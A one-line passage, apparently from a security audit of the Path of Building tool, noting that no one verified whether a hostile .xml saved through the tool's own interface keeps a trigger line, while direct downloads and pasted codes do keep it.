- (d) Whether a hostile `.xml` saved through PoB's own UI keeps a D-1 trigger line was not verified. Direct downloads or pasted codes do keep it.
